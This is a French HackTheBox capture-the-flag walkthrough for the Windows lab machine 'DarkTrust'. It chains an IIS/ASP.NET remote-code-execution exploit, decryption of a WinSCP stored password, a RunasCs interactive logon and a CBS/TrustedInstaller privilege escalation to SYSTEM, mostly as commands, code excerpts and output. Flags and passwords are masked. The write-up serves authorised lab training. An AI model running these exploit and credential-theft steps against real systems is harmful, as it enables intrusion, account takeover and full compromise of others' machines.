---
title: "HTB DarkTrust — Guide d'exploitation détaillé"
aliases:
  - DarkTrust
  - HTB DarkTrust
date: 2026-12-20
platform: HackTheBox
machine: DarkTrust
os: Windows
difficulty: Medium
ip: 10.129.207.80
domain: DARKTRUST
hostname: DarkTrust
status: root
tags:
  - HTB
  - Windows
  - Pentest
  - IIS
  - ASP.NET
  - CVE-2026-142748
  - NemesIIS
  - CVE-2026-88235
  - TrustFall
  - PrivilegeEscalation
---

# HTB DarkTrust — De NemesIIS à TrustFall

> [!info] Organisation des fichiers
> Les scripts utilisés dans ce guide sont rangés dans le sous-dossier `Ressources/` de cette note :
>
> - `Ressources/nemesis_run.py` : client NemesIIS avec SNI/Host explicites ;
> - `Ressources/iis2shell.py` : bibliothèque de génération du payload NemesIIS ;
> - `Ressources/stage_file.py` : transfert de fichiers par le web shell, en base64 ;
> - `Ressources/winscp_decrypt.py` : déchiffrement d'un mot de passe WinSCP ;
> - `Ressources/patch_daedalus.py` : correctif local du PoC DAEDALUS-CBS ;
> - `Ressources/daedalus_patched.exe` : binaire déjà corrigé ;
> - `Ressources/RunasCs.exe` : binaire RunasCs utilisé pour le logon interactif.
>
> Les chemins `Ressources/...` sont relatifs au dossier de cette note. Les commandes sont exécutées depuis ce dossier, sauf mention contraire.

> [!abstract] Résumé
> **DarkTrust** est une machine Windows Server 2025 de difficulté Medium. Seuls deux ports sont exposés : `443/tcp` (IIS / ASP.NET) et `3389/tcp` (RDP avec NLA).
>
> Nous avons compromis la machine en quatre étapes :
>
> 1. **NemesIIS (`CVE-2026-142748`)** : exécution de code non authentifiée dans IIS/ASP.NET, via l'injection du chemin physique dans une directive `#ExternalSource` du compilateur VB.NET.
> 2. **Vol de credentials WinSCP** : le compte de service `DARKTRUST\svc_web` peut lire `C:\Program Files\WinSCP\WinSCP.ini`, qui contient un mot de passe réversible pour `sarah@dc.darktrust.htb`.
> 3. **Logon interactif sans RDP** : `RunasCs.exe` effectue un logon de type 2 (`INTERACTIVE`) avec les identifiants de `sarah`, ce qui fournit le SID `S-1-5-4` nécessaire à l'exploit suivant.
> 4. **TrustFall (`CVE-2026-88235`)** : l'objet COM `ICbsSession9` de CBS, hébergé par `TrustedInstaller`, permet à un utilisateur interactif de faire exécuter une copie de fichier par `TiWorker.exe` en `SYSTEM`.
>
> La chaîne complète est donc :
>
> `DARKTRUST\svc_web` → `DARKTRUST\sarah` (INTERACTIVE) → `NT AUTHORITY\SYSTEM`

> [!warning] Portée, éthique et flags
> Ce guide documente uniquement un laboratoire autorisé HackTheBox. Les flags réels sont remplacés par `<USER_FLAG>` et `<ROOT_FLAG>`. Le mot de passe de `sarah` est également masqué par `<SARAH_PASSWORD>`. Nous ne publions ni secrets, ni identifiants, ni flags dans une note partagée.

---

## 0. Fiche machine

| Champ | Valeur |
|---|---|
| Nom | DarkTrust |
| Plateforme | HackTheBox |
| Difficulté | Medium |
| OS | Windows Server 2025 |
| Build | `10.0.26100` |
| IP | `10.129.207.80` |
| Domaine / NetBIOS | `DARKTRUST` |
| Hôte | `DarkTrust` |
| Ports exposés | `443/tcp`, `3389/tcp` |
| Service web | Microsoft-IIS/10.0, ASP.NET `4.0.30319` |
| Certificat TLS | `CN=DarkTrust`, `SAN DNS:DarkTrust`, auto-signé |
| Point d'entrée | `https://DarkTrust/` (SNI et Host exacts) |

---

## 1. Préparation de l'environnement

### 1.1 Connexion VPN

La machine est accessible via le pack OpenVPN du laboratoire. Dans notre environnement, le VPN tourne dans le conteneur Docker `htb-vpn` avec `machines_us-3.ovpn`.

```bash
docker ps | grep htb-vpn
ip addr show tun0
ip route | grep 10.129
```

Nous vérifions que l'interface `tun0` est présente et que la cible répond au niveau TCP. Le ping ICMP peut être bloqué par le pare-feu Windows ; il ne faut pas en conclure que la machine est hors ligne.

```bash
ping -c 2 10.129.207.80
nmap -Pn -n -p 443,3389 10.129.207.80
```

> [!tip] Ping bloqué, TCP ouvert
> Sur cette machine, `ping` ne répond pas mais `nmap -Pn` voit les ports ouverts. Toujours utiliser `-Pn` pour la reconnaissance.

### 1.2 Piège SNI / Host : utiliser `DarkTrust`

Le serveur IIS est configuré avec une liaison HTTPS qui attend le nom `DarkTrust`. Une requête vers l'IP seule, ou avec un autre nom d'hôte, peut rester bloquée sans réponse HTTP.

Requête qui **bloque** :

```bash
curl -k -sS --max-time 20 https://10.129.207.80/
```

Requête qui **fonctionne** :

```bash
curl -k -sS --max-time 60 \
  --resolve DarkTrust:443:10.129.207.80 \
  https://DarkTrust/ -o index.html
```

Le serveur peut mettre entre 7 et 20 secondes à répondre à une requête dynamique. Il faut donc prévoir un timeout large.

> [!warning] Ne pas utiliser `darktrust.htb` pour le SNI
> Dans notre environnement, `darktrust.htb` provoquait un handshake TLS puis un blocage HTTP. Le nom qui fonctionne est `DarkTrust` (le nom NetBIOS de la machine). Pour les scripts, nous fixons donc :
>
> - SNI : `DarkTrust`
> - en-tête `Host` : `DarkTrust`
> - cible TCP : `10.129.207.80:443`

### 1.3 Vérification TLS

```bash
timeout 15 openssl s_client \
  -connect 10.129.207.80:443 \
  -servername DarkTrust </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```

Résultat attendu :

```text
subject=CN = DarkTrust
issuer=CN = DarkTrust
notBefore=Dec 10 05:40:49 2026 GMT
notAfter=Dec 10 05:50:44 2126 GMT
X509v3 Subject Alternative Name:
    DNS:DarkTrust
```

---

## 2. Reconnaissance

### 2.1 Scan TCP complet

```bash
nmap -Pn -n -p- --min-rate 5000 -T4 \
  -oG Ressources/Preuves/nmap_all.txt 10.129.207.80
```

Résultat :

```text
Host: 10.129.207.80 ()  Status: Up
Host: 10.129.207.80 ()  Ports:
  443/open/tcp//https///,
  3389/open/tcp//ms-wbt-server///
Ignored State: filtered (65533)
```

La surface externe est donc très réduite :

- `443/tcp` : IIS / ASP.NET ;
- `3389/tcp` : RDP avec NLA.

Tous les autres ports sont filtrés. Les services d'administration classiques (`SMB`, `LDAP`, `WinRM`, `RPC`) ne sont pas accessibles.

### 2.2 Détection de services

```bash
nmap -Pn -n -sV -p 443 \
  --script ssl-cert,http-title,http-headers -T4 \
  10.129.207.80
```

Extrait :

```text
443/tcp open  ssl/https?
| ssl-cert:
|   Subject: commonName=DarkTrust
|   Subject Alternative Name: DNS:DarkTrust
|   Issuer: commonName=DarkTrust
|   Public Key type: rsa
|   Public Key bits: 2048
```

La détection HTTP peut être lente ou incomplète à cause du comportement SNI/Host. Le certificat et le service IIS restent identifiables.

```bash
nmap -Pn -n -sV -p 3389 \
  --script rdp-enum-encryption,rdp-ntlm-info -T4 \
  10.129.207.80
```

Extrait :

```text
3389/tcp open  ms-wbt-server  Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-20T09:56:52+00:00
```

Nous retenons :

- machine `DARKTRUST`, build `10.0.26100` (Windows Server 2025) ;
- RDP avec NLA activé (`CredSSP`, `RDSTLS`, `SSL` en succès) ;
- pas de session RDP nécessaire pour l'exploitation.

### 2.3 Fingerprinting web

```bash
curl -k -sS --max-time 60 \
  --resolve DarkTrust:443:10.129.207.80 \
  https://DarkTrust/ -D headers.txt -o index.html
```

En-têtes observés :

```text
HTTP/1.1 200 OK
Cache-Control: private
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Content-Length: 10647
```

La page est une brochure statique « DarkTrust Advisory » avec :

- une page `Default.aspx` qui contient `__VIEWSTATE` et `__VIEWSTATEGENERATOR` ;
- un fichier `Index.html` légèrement différent, accessible directement ;
- aucun formulaire de connexion, aucun paramètre évident.

```bash
grep -oE '(href|src|action)="[^"]+"' index.html | sort -u
```

Résultat :

```text
action="./"
href="#about"
href="#contact"
href="mailto:inquiries@darktrust.htb"
href="#services"
href="#team"
```

### 2.4 Fausses pistes et énumération

Quelques tests utiles pour comprendre la surface :

```bash
curl -k -sS -o /dev/null -w '%{http_code}\n' \
  --resolve DarkTrust:443:10.129.207.80 \
  https://DarkTrust/Default.aspx

curl -k -sS -o /dev/null -w '%{http_code}\n' \
  --resolve DarkTrust:443:10.129.207.80 \
  https://DarkTrust/trace.axd
```

Résultats :

- `Default.aspx` : `200` ;
- `trace.axd` : `403` (le tracing ASP.NET est activé mais réservé aux requêtes locales) ;
- `web.config`, `login.aspx`, `admin.aspx`, `robots.txt` : `404`.

Une énumération de répertoires avec `ffuf` et `raft-small-directories.txt` ne remonte que `aspnet_client` :

```bash
ffuf -u 'https://10.129.207.80/FUZZ' \
  -H 'Host: DarkTrust' \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -t 80 -timeout 30 \
  -mc 200,204,301,302,307,401,403,405 \
  -fs 1245,1921,2500,10647,10659,10456
```

> [!note] Pourquoi cette énumération ne suffit pas
> Le site ne contient pas de panneau d'administration caché ni de fichier de sauvegarde trouvé par les wordlists classiques. La vulnérabilité se situe dans le moteur de compilation ASP.NET lui-même, pas dans une route applicative.

---

## 3. Accès initial — NemesIIS (`CVE-2026-142748`)

### 3.1 Principe de la vulnérabilité

`CVE-2026-142748` (NemesIIS) est une exécution de code non authentifiée dans IIS avec ASP.NET Framework 4.x.

Le générateur de code VB.NET écrit le chemin physique de la requête dans une directive `#ExternalSource("…")` sans échappement. En abusant :

- des segments de session cookieless `/(X(A))/` ;
- de la gestion legacy des `...` interprétés comme `..` par `System.IO.Path` ;
- d'un fichier `default.aspx` présent dans `C:\Windows\WinSxS` ;

il est possible de faire compiler du code VB.NET contrôlé par l'attaquant. La requête est un simple `GET`, sans authentification.

Préconditions :

- IIS avec ASP.NET Framework 4.x ;
- mise à jour de décembre 2026 non installée ;
- `debug="false"` dans `web.config` ;
- `httpRuntime targetFramework` absent ou inférieur à 4.6.2 ;
- un répertoire WinSxS connu.

### 3.2 Segment WinSxS de DarkTrust

Pour cette machine, le segment utilisé est :

```text
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
```

Le script upstream `iis2shell` embarque plusieurs segments, mais pas forcément celui-ci. Il faut donc le passer explicitement avec `--winsxs`.

### 3.3 Adaptation du client au SNI/Host

Le script `iis2shell` standard se connecte à l'hôte présent dans l'URL. Comme `DarkTrust` n'est pas résolu par notre DNS et que l'IP seule bloque, nous utilisons `Ressources/nemesis_run.py`.

Le wrapper fait deux choses :

1. il se connecte à `10.129.207.80:443` ;
2. il force le SNI et l'en-tête `Host` à `DarkTrust`.

Extrait essentiel :

```python
class SNIHTTPSConnection(http.client.HTTPSConnection):
    def __init__(self, host, port, *, sni=None, **kwargs):
        super().__init__(host, port, **kwargs)
        self.sni = sni

    def connect(self):
        http.client.HTTPConnection.connect(self)
        self.sock = self._context.wrap_socket(
            self.sock, server_hostname=self.sni or self.host
        )
```

Le script réutilise ensuite les fonctions de génération de payload de `iis2shell` (`exploit_path`, `vb_lines`, `head_segments`) et envoie la commande dans l'en-tête `X-C0`. La sortie revient en base64 dans `X-O`, avec le code de sortie dans `X-X`.

### 3.4 Premier test : `whoami`

```bash
python3 Ressources/nemesis_run.py \
  --cmd "whoami" \
  --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3 \
  --timeout 90 --retries 2
```

Résultat :

```text
darktrust\svc_web
```

L'exécution est confirmée. Le contexte est le pool applicatif IIS, pas un compte administrateur.

> [!tip] Paramètres utiles
> - `--timeout 90` : le serveur peut être lent ;
> - `--retries 2` : une requête peut revenir vide à cause du comportement IIS/SNI ;
> - `--winsxs` : indispensable si le segment n'est pas dans la liste par défaut ;
> - chaque requête doit utiliser un nonce différent, sinon la page compilée est mise en cache et le constructeur `Shared Sub New` ne se réexécute pas.

### 3.5 Contraintes du canal

Le payload injecté est compilé en VB.NET. Les contraintes observées :

- pas de `/`, `\`, `+`, `|`, `>` ou `"` dans le segment injecté ;
- utiliser `Join-Path`, `$env:` ou `[IO.Path]::Combine` pour construire des chemins ;
- utiliser les guillemets typographiques `“ ”` pour les chaînes VB ;
- utiliser `&` pour la concaténation, jamais `+` ;
- budget d'environ 600 octets pour le chemin ;
- une commande par requête, dans un `cmd.exe` neuf.

Le wrapper `iis2shell` respecte déjà ces contraintes pour le payload de base. Les commandes envoyées dans `X-C0` peuvent en revanche contenir des espaces, des guillemets et des redirections `>>`.

---

## 4. Post-exploitation avec `svc_web`

### 4.1 Contexte et privilèges

```bash
python3 Ressources/nemesis_run.py --cmd "whoami /priv" --timeout 90 --retries 2
```

Résultat :

```text
Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

```bash
python3 Ressources/nemesis_run.py --cmd "whoami /groups" --timeout 90 --retries 2
```

Extrait :

```text
BUILTIN\Users
NT AUTHORITY\BATCH
NT AUTHORITY\Authenticated Users
BUILTIN\IIS_IUSRS
IIS APPPOOL\DefaultAppPool
Mandatory Label\Medium Mandatory Level
```

Points importants :

- `svc_web` **n'a pas** `SeImpersonatePrivilege` ;
- le token est de type **BATCH**, pas **INTERACTIVE** ;
- les techniques « potato » classiques ne sont pas applicables directement.

### 4.2 Flag utilisateur

```bash
python3 Ressources/nemesis_run.py \
  --cmd "type C:\Users\svc_web\Desktop\user.txt" \
  --timeout 90 --retries 2
```

Résultat :

```text
<USER_FLAG>
```

### 4.3 Découverte de WinSCP

Nous cherchons les fichiers de configuration contenant des identifiants :

```bash
python3 Ressources/nemesis_run.py \
  --cmd "dir \"C:\Program Files\WinSCP\"" \
  --timeout 90 --retries 2
```

Le fichier `WinSCP.ini` est présent et lisible par `svc_web` :

```bash
python3 Ressources/nemesis_run.py \
  --cmd "type \"C:\Program Files\WinSCP\WinSCP.ini\"" \
  --timeout 90 --retries 2
```

Extrait utile :

```ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=<PASSWORD_HEX>
```

Le fichier contient aussi :

```ini
[Configuration\Security]
UseMasterPassword=0
MasterPasswordVerifier=
```

Cela signifie que le mot de passe n'est pas protégé par un mot de passe maître WinSCP : le champ `Password` est réversible avec l'algorithme WinSCP.

### 4.4 Déchiffrement du mot de passe WinSCP

Le script `Ressources/winscp_decrypt.py` implémente l'algorithme :

```bash
python3 Ressources/winscp_decrypt.py \
  dc.darktrust.htb sarah '<PASSWORD_HEX>'
```

Résultat :

```text
<SARAH_PASSWORD>
```

L'algorithme repose sur :

- une clé `username + hostname` ;
- la constante `PW_MAGIC = 0xA3` ;
- un flag `0xFF` pour le format récent ;
- une transformation nibble par nibble ;
- la suppression d'un préfixe factice.

Extrait du script :

```python
def dec_next_char(data):
    a, b = data[0], data[1]
    value = ~(((a << 4) + b) ^ PW_MAGIC) & 0xFF
    return value, data[2:]

def decrypt(host, username, hex_password):
    key = username + host
    data = [int(c, 16) for c in hex_password]
    flag, data = dec_next_char(data)
    if flag == PW_FLAG:
        _, data = dec_next_char(data)
        length, data = dec_next_char(data)
    else:
        length = flag
    dummy, data = dec_next_char(data)
    data = data[dummy * 2:]
    clear = ""
    for _ in range(length):
        value, data = dec_next_char(data)
        clear += chr(value)
    if flag == PW_FLAG:
        clear = clear[len(key):]
    return clear
```

> [!warning] Secret
> Le mot de passe réel n'est pas recopié dans cette note. Il est conservé hors du coffre ou dans une entrée protégée séparée.

---

## 5. Transfert d'outils sans egress

### 5.1 Contrainte réseau

La cible ne peut pas initier de connexion sortante vers notre machine : pas de reverse shell, pas de `certutil -urlcache`, pas de téléchargement HTTP direct. Tout doit passer par le canal HTTP entrant du web shell.

La méthode utilisée est simple :

1. encoder le binaire local en base64 ;
2. envoyer des morceaux avec `echo <chunk>>>fichier.b64` ;
3. décoder sur la cible avec `certutil -decode` ;
4. vérifier le SHA-256 avec `certutil -hashfile`.

### 5.2 Test de transfert

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'echo SGVsbG8=>>C:\Users\Public\t.b64' \
  --timeout 90 --retries 2
```

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'certutil -decode C:\Users\Public\t.b64 C:\Users\Public\t.txt' \
  --timeout 90 --retries 2
```

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'type C:\Users\Public\t.txt' \
  --timeout 90 --retries 2
```

Résultat :

```text
Hello
```

Le canal d'écriture fonctionne.

### 5.3 Script `stage_file.py`

Le script `Ressources/stage_file.py` automatise :

- le nettoyage des anciens fichiers ;
- le découpage en morceaux de 4 000 caractères ;
- l'écriture avec `echo ...>>...` ;
- le décodage `certutil -decode` ;
- la vérification du SHA-256 ;
- le nettoyage du fichier `.b64`.

Utilisation :

```bash
python3 Ressources/stage_file.py \
  Ressources/RunasCs.exe 'C:\Users\Public\RunasCs.exe' \
  --chunk 4000 --timeout 90 --retries 3
```

```bash
python3 Ressources/stage_file.py \
  Ressources/daedalus_patched.exe 'C:\Users\Public\daedalus.exe' \
  --chunk 4000 --timeout 90 --retries 3
```

Hashs de référence :

```text
RunasCs.exe
29955ba1e2193047ee5f4561445f81e218ae4de1a295f8fd296ad536bf381f17

daedalus_patched.exe
f0903326e1c3dd3e332b54f6f0443f223ebba80351c58b0bddf6d19e33093b73
```

### 5.4 Correctif local du PoC DAEDALUS-CBS

Le PoC public `daedalus_cbs.exe` effectue un contrôle côté appelant :

```c
if (!IsRegistryType(typeArg) &&
    GetFileAttributesW(srcFull) == INVALID_FILE_ATTRIBUTES) {
    fwprintf(stderr, L"source does not exist: %ls\n", srcFull);
    return 3;
}
```

Problème : `sarah` ne peut pas lire les attributs de `C:\Users\Administrator\Desktop\root.txt`. Le PoC s'arrête donc avant d'appeler l'objet COM, alors que la lecture réelle sera effectuée plus tard par `TiWorker.exe` en `SYSTEM`.

Dans le binaire fourni, le contrôle correspond à :

```asm
140002625  call [GetFileAttributesW]
14000262b  83 f8 ff        cmp eax, 0xffffffff
14000262e  0f 85 ...       jne <suite normale>
```

Nous remplaçons l'immédiat `0xffffffff` par `0` :

```asm
14000262b  83 f8 00        cmp eax, 0
```

Ainsi, `GetFileAttributesW` renvoie `0xffffffff` (`INVALID_FILE_ATTRIBUTES`) pour le fichier inaccessible ; la comparaison avec `0` donne « différent », et le `jne` saute vers la suite normale. Le contrôle est contourné sans modifier la logique COM.

Script :

```bash
python3 Ressources/patch_daedalus.py \
  daedalus_cbs.exe daedalus_patched.exe
```

Vérification :

```bash
objdump -d -M intel \
  --start-address=0x140002622 \
  --stop-address=0x140002638 \
  daedalus_patched.exe
```

Extrait attendu :

```asm
140002622: 48 89 f9              mov    rcx,rdi
140002625: ff 15 15 fd 00 00     call   QWORD PTR [rip+0xfd15]
14000262b: 83 f8 00              cmp    eax,0x0
14000262e: 0f 85 51 f8 ff ff     jne    0x140001e85
```

> [!danger] Offset spécifique au binaire
> L'offset `0x1a2d` correspond au binaire `daedalus_cbs.exe` du dépôt public utilisé lors du laboratoire. Si le binaire change, vérifier la séquence avec `objdump` avant d'appliquer le patch. Une autre option consiste à supprimer le contrôle dans `src/daedalus.c` et à recompiler avec MinGW-w64.

---

## 6. Logon interactif avec RunasCs

### 6.1 Pourquoi un logon interactif ?

TrustFall nécessite un token contenant le SID `INTERACTIVE` (`S-1-5-4`). Le compte `svc_web` possède seulement `NT AUTHORITY\BATCH`, ce qui ne suffit pas pour activer l'objet COM CBS.

Deux approches existent :

- ouvrir une session RDP avec `sarah` ;
- utiliser `CreateProcessWithLogonW` depuis le web shell.

La seconde est plus discrète et ne dépend pas de l'interface graphique. `RunasCs` configure correctement le window station et le desktop, effectue un logon de type 2 et capture la sortie standard.

### 6.2 Vérification du compte

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'C:\Users\Public\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c whoami /user" -d DARKTRUST -l 2 -t 60000' \
  --timeout 120 --retries 2
```

Résultat :

```text
USER INFORMATION
----------------

User Name       SID
=============== =============================================
darktrust\sarah S-1-5-21-1152179935-589108180-1989892463-1001
```

Le compte est bien `DARKTRUST\sarah`.

> [!tip] Paramètres RunasCs
> - `-d DARKTRUST` : domaine NetBIOS ;
> - `-l 2` : logon interactif ;
> - `-t 60000` : timeout en millisecondes ;
> - le binaire doit être exécuté depuis `svc_web`, qui n'a besoin d'aucun privilège particulier pour appeler `CreateProcessWithLogonW`.

### 6.3 Vérification de la primitive TrustFall

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'C:\Users\Public\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c cd /d C:\Users\Public && C:\Users\Public\daedalus.exe check" -d DARKTRUST -l 2 -t 90000' \
  --timeout 150 --retries 2
```

Résultat :

```text
CVE-2026-88235 | TRUSTEDINSTALLER PRIMITIVE

  INTERACTIVE token:                         yes
  CoInitializeEx                               0x00000000
  CoInitializeSecurity                         0x00000000
  CoCreateInstance(ICbsSession9)               0x00000000
  ICbsSession9::Initialize                     0x00000000
  CreateExternalTransformerExecutor            0x00000000
  [VULNERABLE] Low-privilege INTERACTIVE caller obtained the privileged executor.
```

La primitive est accessible.

---

## 7. Élévation de privilèges — TrustFall (`CVE-2026-88235`)

### 7.1 Principe

`CVE-2026-88235` (TrustFall) est une erreur d'autorisation dans le service CBS (`Component-Based Servicing`).

L'objet COM `ICbsSession9` est hébergé par `TrustedInstaller` et s'exécute en `LocalSystem`. Ses permissions d'activation autorisent les utilisateurs `INTERACTIVE`. Un utilisateur interactif peut donc :

1. créer l'objet COM et initialiser un environnement de servicing « offline » fourni par l'appelant ;
2. installer un manifeste sélectionnant le transformer `CopyData` avec des chemins arbitraires ;
3. appeler `Commit`, ce qui fait exécuter la copie par `TiWorker.exe` en `SYSTEM`.

C'est une primitive de copie/déplacement/suppression de fichiers en `SYSTEM`, sans shell.

### 7.2 Copie du flag root

Le PoC doit être lancé depuis un répertoire accessible en écriture, car il crée un répertoire de travail `poc-<pid>-<timestamp>` dans le répertoire courant. `System32` n'est pas accessible en écriture pour `sarah`.

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'C:\Users\Public\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c cd /d C:\Users\Public && C:\Users\Public\daedalus.exe copy --src C:\Users\Administrator\Desktop\root.txt --dst C:\Users\Public\rt.txt" -d DARKTRUST -l 2 -t 120000' \
  --timeout 180 --retries 2
```

Extrait de sortie :

```text
CVE-2026-88235 | TRUSTEDINSTALLER PRIMITIVE

  operation:   copy
  type:        File
  src:         C:\Users\Administrator\Desktop\root.txt
  dst:         C:\Users\Public
  name:        rt.txt
  run-root:    C:\Users\Public\poc-3948-2134593
  file-storage: C:\Users\Public\poc-3948-2134593\pseudo
  manifest:    C:\Users\Public\poc-3948-2134593\manifest.xml
  template:    C:\Users\Default\NTUSER.DAT (65536 bytes)
  ref-image:   C:\Users\Public\poc-3948-2134593\poc-ref
  CoInitializeEx                               0x00000000
  CoInitializeSecurity                         0x00000000
  CoCreateInstance(ICbsSession9)               0x00000000
  ICbsSession9::Initialize                     0x00000000
  CreateExternalTransformerExecutor            0x00000000
  Executor::Initialize                         0x00000000
  Executor::Install                            0x00000000
  Executor::Commit                             0x00000000
  [*] COPY DATA SUCCESS
  target-exists: yes
```

### 7.3 Lecture du flag root

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'type C:\Users\Public\rt.txt' \
  --timeout 90 --retries 2
```

Résultat :

```text
<ROOT_FLAG>
```

### 7.4 Nettoyage

Une fois les preuves récupérées, nous supprimons les binaires et le fichier copié :

```bash
python3 Ressources/nemesis_run.py \
  --cmd 'del /q C:\Users\Public\RunasCs.exe C:\Users\Public\daedalus.exe C:\Users\Public\rt.txt C:\Users\Public\t.b64 C:\Users\Public\t.txt' \
  --timeout 90 --retries 2
```

Les répertoires `poc-*` peuvent être supprimés de la même manière si nécessaire.

---

## 8. Chaîne d'exploitation résumée

```text
Internet / VPN
      │
      ▼
10.129.207.80:443 (IIS 10.0 / ASP.NET 4.0.30319)
      │
      │  CVE-2026-142748 — NemesIIS
      │  injection du chemin dans #ExternalSource
      ▼
DARKTRUST\svc_web
      │
      ├─ lecture de user.txt
      ├─ lecture de C:\Program Files\WinSCP\WinSCP.ini
      │     └─ mot de passe réversible de sarah@dc.darktrust.htb
      ▼
DARKTRUST\sarah (logon type 2 via RunasCs)
      │  token INTERACTIVE
      ▼
TrustFall — CVE-2026-88235
      │  ICbsSession9 / CopyData
      ▼
TiWorker.exe (NT AUTHORITY\SYSTEM)
      │  copie de root.txt vers C:\Users\Public
      ▼
root
```

---

## 9. Difficultés rencontrées et leçons

| Difficulté | Cause | Solution |
|---|---|---|
| `curl https://10.129.207.80/` bloque | Liaison IIS attend un SNI/Host précis | Utiliser `--resolve DarkTrust:443:10.129.207.80 https://DarkTrust/` |
| `darktrust.htb` ne répond pas | Nom d'hôte non reconnu par IIS | Utiliser le nom NetBIOS `DarkTrust` |
| Réponses HTTP très lentes | Pages ASP.NET dynamiques / comportement IIS | Timeout 60–120 s et retries |
| `trace.axd` en 403 | `localOnly="true"` | Impossible à contourner avec `X-Forwarded-For` |
| Aucun panneau caché trouvé | La faille est dans le compilateur ASP.NET | Utiliser NemesIIS, pas une route applicative |
| `svc_web` n'a pas `SeImpersonate` | Compte de service IIS standard | Ne pas utiliser de potato |
| Les potatoes échouent sur Server 2025 | RPCSS renvoie `NETWORK SERVICE` / `Identification` | Utiliser TrustFall |
| TrustFall exige `INTERACTIVE` | `svc_web` est `BATCH` | `RunasCs --logon-type 2` |
| DAEDALUS dit « source does not exist » | `GetFileAttributesW` est exécuté avec le token de `sarah` | Patcher le contrôle ou recompiler |
| `CreateDirectoryW` échoue | CWD par défaut `System32` non inscriptible | `cd /d C:\Users\Public` avant le PoC |
| Pas d'egress | Pare-feu cible | Transfert base64 via le web shell |

> [!tip] Leçon principale
> Le point difficile n'est pas seulement l'exploit initial : c'est de construire un canal fiable pour transférer des binaires et de comprendre qu'un exploit local prévu pour un utilisateur interactif peut être déclenché depuis un service IIS avec `CreateProcessWithLogonW`.

---

## 10. Checklist de reproduction rapide

1. Vérifier le VPN et `tun0`, puis `nmap -Pn -n -p- 10.129.207.80`.
2. Confirmer `443/tcp` (IIS/ASP.NET) et `3389/tcp` (RDP/NLA).
3. Utiliser le SNI/Host `DarkTrust` pour toutes les requêtes HTTPS.
4. Lancer `nemesis_run.py --cmd whoami` avec le segment WinSxS `...4.0.15912.0_none_f151494915932ca3`.
5. Lire `C:\Users\svc_web\Desktop\user.txt` → `<USER_FLAG>`.
6. Lire `C:\Program Files\WinSCP\WinSCP.ini` et déchiffrer le champ `Password`.
7. Transférer `RunasCs.exe` et `daedalus_patched.exe` via `stage_file.py`.
8. Vérifier `RunasCs.exe ... whoami /user -d DARKTRUST -l 2`.
9. Vérifier `daedalus.exe check` → `INTERACTIVE token: yes`.
10. Lancer `daedalus.exe copy --src C:\Users\Administrator\Desktop\root.txt --dst C:\Users\Public\rt.txt`.
11. Lire `C:\Users\Public\rt.txt` → `<ROOT_FLAG>`.
12. Nettoyer les binaires et fichiers temporaires.

---

## 11. Annexes

### 11.1 Arborescence des ressources

```text
CTF/HTB/DarkTrust/
├── HTB DarkTrust — Guide d'exploitation détaillé.md
└── Ressources/
    ├── daedalus_patched.exe
    ├── iis2shell.py
    ├── nemesis_run.py
    ├── patch_daedalus.py
    ├── Preuves/
    │   └── nmap_all.txt
    ├── RunasCs.exe
    ├── stage_file.py
    └── winscp_decrypt.py
```

### 11.2 Commandes essentielles

```bash
# Foothold
python3 Ressources/nemesis_run.py \
  --cmd "whoami" \
  --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3

# Flag utilisateur
python3 Ressources/nemesis_run.py \
  --cmd "type C:\Users\svc_web\Desktop\user.txt"

# WinSCP
python3 Ressources/nemesis_run.py \
  --cmd "type \"C:\Program Files\WinSCP\WinSCP.ini\""

python3 Ressources/winscp_decrypt.py \
  dc.darktrust.htb sarah '<PASSWORD_HEX>'

# Transfert
python3 Ressources/stage_file.py \
  Ressources/RunasCs.exe 'C:\Users\Public\RunasCs.exe'

python3 Ressources/stage_file.py \
  Ressources/daedalus_patched.exe 'C:\Users\Public\daedalus.exe'

# Logon interactif
python3 Ressources/nemesis_run.py \
  --cmd 'C:\Users\Public\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c whoami /user" -d DARKTRUST -l 2 -t 60000'

# TrustFall
python3 Ressources/nemesis_run.py \
  --cmd 'C:\Users\Public\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c cd /d C:\Users\Public && C:\Users\Public\daedalus.exe copy --src C:\Users\Administrator\Desktop\root.txt --dst C:\Users\Public\rt.txt" -d DARKTRUST -l 2 -t 120000'

# Flag root
python3 Ressources/nemesis_run.py \
  --cmd "type C:\Users\Public\rt.txt"
```

### 11.3 Références

- `CVE-2026-142748` — NemesIIS, RCE non authentifiée dans ASP.NET Framework 4.x.
- `CVE-2026-88235` — TrustFall, primitive CBS / TrustedInstaller.
- `iis2shell` — implémentation Python de NemesIIS : `https://github.com/luizviana/iis2shell`
- `RunasCs` — logon alternatif avec contrôle du type de logon : `https://github.com/antonioCoco/RunasCs`
- `DAEDALUS-CBS` — PoC TrustFall : `https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS`

> [!success] Résultat
